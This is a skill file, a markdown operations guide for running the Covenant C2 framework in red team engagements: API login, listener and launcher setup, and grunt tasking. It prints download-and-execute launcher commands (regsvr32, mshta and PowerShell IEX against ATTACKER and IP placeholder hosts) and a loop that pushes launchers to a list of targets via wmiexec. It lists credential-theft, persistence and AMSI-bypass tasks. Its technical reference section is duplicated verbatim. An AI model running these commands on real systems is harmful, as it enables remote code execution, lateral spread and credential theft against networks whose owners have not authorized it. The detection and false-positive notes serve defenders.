---
name: performing-red-team-with-covenant
description: Conducts red team operations using the Covenant C2 framework for authorized
  adversary simulation, covering listener setup, grunt deployment, task execution,
  and lateral movement tracking. Use when standing up or operating a Covenant command-and-control
  server for an authorized red team engagement.
domain: cybersecurity
subdomain: red-team
tags:
- red-team
- c2
- covenant
- adversary-simulation
- penetration-testing
version: '1.0'
author: mahipal
license: Apache-2.0
nist_csf:
- ID.RA-01
- GV.OV-02
- DE.AE-07
mitre_attack:
- T1595
- T1190
- T1059
- T1078
- T1021
---
# Performing Red Team Operations with Covenant C2

## Overview

Covenant is a collaborative .NET C2 framework for red teamers that provides a Swagger-documented REST API for managing listeners, launchers, grunts (agents), and tasks. This skill covers automating Covenant operations through its API for authorized red team engagements: creating HTTP/HTTPS listeners, generating binary and PowerShell launchers, deploying grunts, executing tasks on compromised hosts, and tracking lateral movement.


## When to Use

- When conducting security assessments that involve performing red team with covenant
- When following incident response procedures for related security events
- When performing scheduled security testing or auditing activities
- When validating security controls through hands-on testing

## Prerequisites

- Covenant C2 server deployed (Docker or .NET 6)
- Python 3.9+ with `requests` library
- Covenant API token (obtained via /api/users/login)
- Written authorization for red team engagement
- Isolated lab or authorized target environment

## Steps

### Step 1: Authenticate to Covenant API
Obtain a JWT token by posting credentials to /api/users/login endpoint.

### Step 2: Create Listener
Configure an HTTP or HTTPS listener with callback URLs and bind address.

### Step 3: Generate Launcher
Create a binary, PowerShell, or MSBuild launcher tied to the listener for grunt deployment.

### Step 4: Deploy and Manage Grunts
Monitor grunt callbacks, execute tasks, and collect output from compromised hosts.

### Step 5: Document Operations
Generate an operations report documenting all actions, timestamps, and findings.

## Expected Output

JSON report with listener configuration, active grunts, executed tasks, and task output for engagement documentation.


## Skill Improvement Loop — Authoritative Technical Reference

### Prerequisites

- Server: .NET Core SDK 3.1 (or Docker); clone with submodules:
  ```bash
  git clone --recurse-submodules https://github.com/cobbr/Covenant
  cd Covenant/Covenant
  dotnet run
  ```
  or Docker with required ports exposed:
  ```bash
  docker build -t covenant .
  docker run -it -p 7443:7443 -p 80:80 -p 443:443 --name covenant -v /abs/path/Covenant/Covenant/Data:/app/Data covenant
  ```
- Initial registration via browser at https://127.0.0.1:7443; open registration closes after first admin.
- API tooling: Python 3.9+ with requests, curl, jq; Swagger UI at https://<host>:7443/swagger.
- Endpoints: HTTP/HTTPS listeners require PFX certificate for SSL; bridge listeners require a compatible C2Bridge.
- Targets: .NET Framework-compatible launchers (Net35/Net40) and appropriate execution permissions.
- Authorization: written engagement scope, isolated/authorized environment, deconfliction plan.

### Signals

- Default listener profile: URLs /en-us/index.html,/en-us/docs.html; User-Agent Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; Win64; x64; Trident/5.0).
- Beaconing: periodic HTTP GET/POST to listener URLs; Grunt GUID appears in a query string or HTTP request header.
- Dynamic payloads: Roslyn recompilation + ConfuserEx obfuscation on Grunt/task generation.
- In-memory execution: .NET assemblies loaded via Assembly.Load(); no required malicious file on disk.
- Default ports: Covenant web/API 7443; common listener ports 80, 443.
- API paths: /api/users/login, /api/grunts, /api/grunttasks, /api/launchers/powershell/{id}.
- Host indicators: CLR loading in unusual processes, CreateRemoteThread, process injection, AMSI patching.
- AD indicators: DCSync from non-DCs, Kerberoasting/AS-REP roasting, broad LDAP enumeration.

### Techniques with commands

Authentication:
```bash
curl -k https://127.0.0.1:7443/api/users/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password": "***"}'
```

Native HTTP listener configuration: Name, BindAddress (usually 0.0.0.0), BindPort, ConnectPort, ConnectAddresses, Urls, UseSSL, SSLCertificate, SSLCertificatePassword, HttpProfile.

Bridge listener configuration: Name, BindAddress, BindPort, ConnectPort, ConnectAddress, BridgeProfile with compatible BridgeMessengerCode.

Launchers: Binary, ShellCode, PowerShell, MSBuild, InstallUtil, Mshta, Regsvr32, Wmic, Cscript, Wscript.

Execution examples:
```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe payload.xml
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=false /U payload.exe
regsvr32 /s /n /u /i:http://ATTACKER/launcher.sct scrobj.dll
mshta http://ATTACKER/launcher.hta
```

API automation:
```bash
TOKEN=$(curl -sk -X POST https://127.0.0.1:7443/api/users/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password": "***"}' | jq -r '.covenantToken')
curl -sk https://127.0.0.1:7443/api/grunts -H "Authorization: Bearer ***"
curl -sk -X POST https://127.0.0.1:7443/api/grunttasks \
  -H "Authorization: Bearer ***" -H "Content-Type: application/json" \
  -d '{"Type":"GruntTask","GruntId":1,"Command":"whoami"}'
```

Grunt tasking examples: whoami, hostname, pwd, ls, cat, download, upload, ps, kill, getpid, ppid, mimikatz, logonpasswords, lsadump, dcsync, golden, Rubeus kerberoast/asreproast, SharpHound -c All, WMIGrunt, DCOMGrunt, BypassUACGrunt, PowerShellRemotingGrunt, PersistStartup, PersistWMI, PersistAutorun, BypassAmsi, BypassUAC, Screenshot.

Custom HTTP profile: must include Grunt GUID in a query string in every HttpUrl, or one HttpRequestHeader name/value. Profile fields: MessageTransform, HttpUrls, HttpRequestHeaders, HttpResponseHeaders, HttpPostRequest, HttpGetResponse, HttpPostResponse.

### Validation

- Server responds at https://<host>:7443; Swagger loads at /swagger.
- Login returns success and a usable JWT.
- Listener appears active and bind/connect values are reachable.
- Grunt callback appears in Grunts table; delay/jitter settings reflect expected cadence.
- Tasking returns output in Taskings tab/API.
- API calls return HTTP 200 and expected JSON.
- For HTTPS, PFX certificate and password are valid.
- Confirm listener profile GUID placement before generating launchers.

### False-positive rules

- Legitimate .NET applications can load CLR and assemblies; correlate with process ancestry and command line.
- MSBuild/InstallUtil may be used by legitimate developers and build pipelines.
- Default Covenant User-Agent may be customized; absence of default UA does not clear suspicion.
- Beacon-like periodicity can occur in legitimate polling/update traffic; require multiple indicators.
- CDN/domain-fronted traffic may resemble legitimate application traffic.
- Shared proxy/web logs can attribute a common UA to many hosts; validate source/destination pairs.
- Jittered callbacks may evade simple interval rules; use statistical beacon analysis.

### Edge cases

- Low-numbered listener ports require elevated privileges.
- Docker must explicitly expose every listener port; relative volume paths fail.
- Profile cannot be edited while associated with an active listener.
- .NET version mismatch between launcher and target runtime breaks execution.
- KillDate and time zones can silently terminate Grunts.
- Multi-address failover depends on all ConnectAddresses being reachable.
- Token/session expiry can interrupt automation; re-authenticate on 401.
- Bridge listeners require a compatible C2Bridge; otherwise no Grunt communication.
- Dynamic compilation can fail if required reference assemblies are missing.

### Examples

Minimal API session:
```bash
TOKEN=$(curl -sk -X POST https://covenant.example:7443/api/users/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password": "***"}' | jq -r '.covenantToken')
curl -sk https://covenant.example:7443/api/grunts -H "Authorization: Bearer ***"
```

HTTP listener settings:
```text
Name: HTTP-Listener-80
BindAddress: 0.0.0.0
BindPort: 80
ConnectAddress: ATTACKER_IP
ConnectPort: 80
UseSSL: false
Profile: DefaultHttpProfile
URLs: /en-us/index.html,/en-us/docs.html
User Agent: Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; Win64; x64; Trident/5.0)
```

PowerShell launcher execution:
```powershell
powershell.exe -exec bypass -c "IEX (New-Object Net.WebClient).DownloadString('http://IP/launcher.ps1')"
```

Batch deployment:
```bash
LAUNCHER=$(curl -sk -X GET "$COVENANT_URL/api/launchers/powershell/1" \
  -H "Authorization: Bearer ***" | jq -r '.LauncherString')
while read -r target; do
  impacket-wmiexec "$DOMAIN/$USERNAME:$PASSWORD@$target" \
    "powershell -exec bypass -c \"$LAUNCHER\""
  sleep 5
done < targets.txt
```

### Sources

- Covenant GitHub repository: https://github.com/cobbr/Covenant
- Covenant Wiki home: https://github.com/cobbr/Covenant/wiki
- Installation and Startup: https://github.com/cobbr/Covenant/wiki/Installation-And-Startup
- Listeners: https://github.com/cobbr/Covenant/wiki/Listeners
- Bridge Listeners: https://github.com/cobbr/Covenant/wiki/Bridge-Listeners
- Launchers: https://github.com/cobbr/Covenant/wiki/Launchers
- Listener Profiles: https://github.com/cobbr/Covenant/wiki/Listener-Profiles
- Grunt Interaction: https://github.com/cobbr/Covenant/wiki/Grunt-Interaction
- Building Tasks: https://github.com/cobbr/Covenant/wiki/Building-Tasks
- Using the API: https://github.com/cobbr/Covenant/wiki/Using-The-API
- Covenant cheat sheet: https://1337skills.com/cheatsheets/covenant/
- OffensiveRamen cheat sheet: https://offensiveramen.com/cheatsheets/covenant
- Netwrix Covenant tutorial: https://netwrix.com/en/resources/blog/covenant-c2-tutorial/
- RedFoxSec Covenant guide: https://www.redfoxsec.com/blog/covenant-c2-framework-a-complete-guide-for-red-team-operators
- C2-Profiler: https://github.com/mazen91111/C2-Profiler
- Splunk HTTP C2 Framework User Agent detection: https://research.splunk.com/network/229dc225-6abe-4d28-89fd-edf874086162/


## Skill Improvement Loop — Authoritative Technical Reference

### Prerequisites

- Server: .NET Core SDK 3.1 (or Docker); clone with submodules:
  ```bash
  git clone --recurse-submodules https://github.com/cobbr/Covenant
  cd Covenant/Covenant
  dotnet run
  ```
  or Docker with required ports exposed:
  ```bash
  docker build -t covenant .
  docker run -it -p 7443:7443 -p 80:80 -p 443:443 --name covenant -v /abs/path/Covenant/Covenant/Data:/app/Data covenant
  ```
- Initial registration via browser at https://127.0.0.1:7443; open registration closes after first admin.
- API tooling: Python 3.9+ with requests, curl, jq; Swagger UI at https://<host>:7443/swagger.
- Endpoints: HTTP/HTTPS listeners require PFX certificate for SSL; bridge listeners require a compatible C2Bridge.
- Targets: .NET Framework-compatible launchers (Net35/Net40) and appropriate execution permissions.
- Authorization: written engagement scope, isolated/authorized environment, deconfliction plan.

### Signals

- Default listener profile: URLs /en-us/index.html,/en-us/docs.html; User-Agent Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; Win64; x64; Trident/5.0).
- Beaconing: periodic HTTP GET/POST to listener URLs; Grunt GUID appears in a query string or HTTP request header.
- Dynamic payloads: Roslyn recompilation + ConfuserEx obfuscation on Grunt/task generation.
- In-memory execution: .NET assemblies loaded via Assembly.Load(); no required malicious file on disk.
- Default ports: Covenant web/API 7443; common listener ports 80, 443.
- API paths: /api/users/login, /api/grunts, /api/grunttasks, /api/launchers/powershell/{id}.
- Host indicators: CLR loading in unusual processes, CreateRemoteThread, process injection, AMSI patching.
- AD indicators: DCSync from non-DCs, Kerberoasting/AS-REP roasting, broad LDAP enumeration.

### Techniques with commands

Authentication:
```bash
curl -k https://127.0.0.1:7443/api/users/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password": "***"}'
```

Native HTTP listener configuration: Name, BindAddress (usually 0.0.0.0), BindPort, ConnectPort, ConnectAddresses, Urls, UseSSL, SSLCertificate, SSLCertificatePassword, HttpProfile.

Bridge listener configuration: Name, BindAddress, BindPort, ConnectPort, ConnectAddress, BridgeProfile with compatible BridgeMessengerCode.

Launchers: Binary, ShellCode, PowerShell, MSBuild, InstallUtil, Mshta, Regsvr32, Wmic, Cscript, Wscript.

Execution examples:
```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe payload.xml
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=false /U payload.exe
regsvr32 /s /n /u /i:http://ATTACKER/launcher.sct scrobj.dll
mshta http://ATTACKER/launcher.hta
```

API automation:
```bash
TOKEN=$(curl -sk -X POST https://127.0.0.1:7443/api/users/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password": "***"}' | jq -r '.covenantToken')
curl -sk https://127.0.0.1:7443/api/grunts -H "Authorization: Bearer ***"
curl -sk -X POST https://127.0.0.1:7443/api/grunttasks \
  -H "Authorization: Bearer ***" -H "Content-Type: application/json" \
  -d '{"Type":"GruntTask","GruntId":1,"Command":"whoami"}'
```

Grunt tasking examples: whoami, hostname, pwd, ls, cat, download, upload, ps, kill, getpid, ppid, mimikatz, logonpasswords, lsadump, dcsync, golden, Rubeus kerberoast/asreproast, SharpHound -c All, WMIGrunt, DCOMGrunt, BypassUACGrunt, PowerShellRemotingGrunt, PersistStartup, PersistWMI, PersistAutorun, BypassAmsi, BypassUAC, Screenshot.

Custom HTTP profile: must include Grunt GUID in a query string in every HttpUrl, or one HttpRequestHeader name/value. Profile fields: MessageTransform, HttpUrls, HttpRequestHeaders, HttpResponseHeaders, HttpPostRequest, HttpGetResponse, HttpPostResponse.

### Validation

- Server responds at https://<host>:7443; Swagger loads at /swagger.
- Login returns success and a usable JWT.
- Listener appears active and bind/connect values are reachable.
- Grunt callback appears in Grunts table; delay/jitter settings reflect expected cadence.
- Tasking returns output in Taskings tab/API.
- API calls return HTTP 200 and expected JSON.
- For HTTPS, PFX certificate and password are valid.
- Confirm listener profile GUID placement before generating launchers.

### False-positive rules

- Legitimate .NET applications can load CLR and assemblies; correlate with process ancestry and command line.
- MSBuild/InstallUtil may be used by legitimate developers and build pipelines.
- Default Covenant User-Agent may be customized; absence of default UA does not clear suspicion.
- Beacon-like periodicity can occur in legitimate polling/update traffic; require multiple indicators.
- CDN/domain-fronted traffic may resemble legitimate application traffic.
- Shared proxy/web logs can attribute a common UA to many hosts; validate source/destination pairs.
- Jittered callbacks may evade simple interval rules; use statistical beacon analysis.

### Edge cases

- Low-numbered listener ports require elevated privileges.
- Docker must explicitly expose every listener port; relative volume paths fail.
- Profile cannot be edited while associated with an active listener.
- .NET version mismatch between launcher and target runtime breaks execution.
- KillDate and time zones can silently terminate Grunts.
- Multi-address failover depends on all ConnectAddresses being reachable.
- Token/session expiry can interrupt automation; re-authenticate on 401.
- Bridge listeners require a compatible C2Bridge; otherwise no Grunt communication.
- Dynamic compilation can fail if required reference assemblies are missing.

### Examples

Minimal API session:
```bash
TOKEN=$(curl -sk -X POST https://covenant.example:7443/api/users/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password": "***"}' | jq -r '.covenantToken')
curl -sk https://covenant.example:7443/api/grunts -H "Authorization: Bearer ***"
```

HTTP listener settings:
```text
Name: HTTP-Listener-80
BindAddress: 0.0.0.0
BindPort: 80
ConnectAddress: ATTACKER_IP
ConnectPort: 80
UseSSL: false
Profile: DefaultHttpProfile
URLs: /en-us/index.html,/en-us/docs.html
User Agent: Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; Win64; x64; Trident/5.0)
```

PowerShell launcher execution:
```powershell
powershell.exe -exec bypass -c "IEX (New-Object Net.WebClient).DownloadString('http://IP/launcher.ps1')"
```

Batch deployment:
```bash
LAUNCHER=$(curl -sk -X GET "$COVENANT_URL/api/launchers/powershell/1" \
  -H "Authorization: Bearer ***" | jq -r '.LauncherString')
while read -r target; do
  impacket-wmiexec "$DOMAIN/$USERNAME:$PASSWORD@$target" \
    "powershell -exec bypass -c \"$LAUNCHER\""
  sleep 5
done < targets.txt
```

### Sources

- Covenant GitHub repository: https://github.com/cobbr/Covenant
- Covenant Wiki home: https://github.com/cobbr/Covenant/wiki
- Installation and Startup: https://github.com/cobbr/Covenant/wiki/Installation-And-Startup
- Listeners: https://github.com/cobbr/Covenant/wiki/Listeners
- Bridge Listeners: https://github.com/cobbr/Covenant/wiki/Bridge-Listeners
- Launchers: https://github.com/cobbr/Covenant/wiki/Launchers
- Listener Profiles: https://github.com/cobbr/Covenant/wiki/Listener-Profiles
- Grunt Interaction: https://github.com/cobbr/Covenant/wiki/Grunt-Interaction
- Building Tasks: https://github.com/cobbr/Covenant/wiki/Building-Tasks
- Using the API: https://github.com/cobbr/Covenant/wiki/Using-The-API
- Covenant cheat sheet: https://1337skills.com/cheatsheets/covenant/
- OffensiveRamen cheat sheet: https://offensiveramen.com/cheatsheets/covenant
- Netwrix Covenant tutorial: https://netwrix.com/en/resources/blog/covenant-c2-tutorial/
- RedFoxSec Covenant guide: https://www.redfoxsec.com/blog/covenant-c2-framework-a-complete-guide-for-red-team-operators
- C2-Profiler: https://github.com/mazen91111/C2-Profiler
- Splunk HTTP C2 Framework User Agent detection: https://research.splunk.com/network/229dc225-6abe-4d28-89fd-edf874086162/

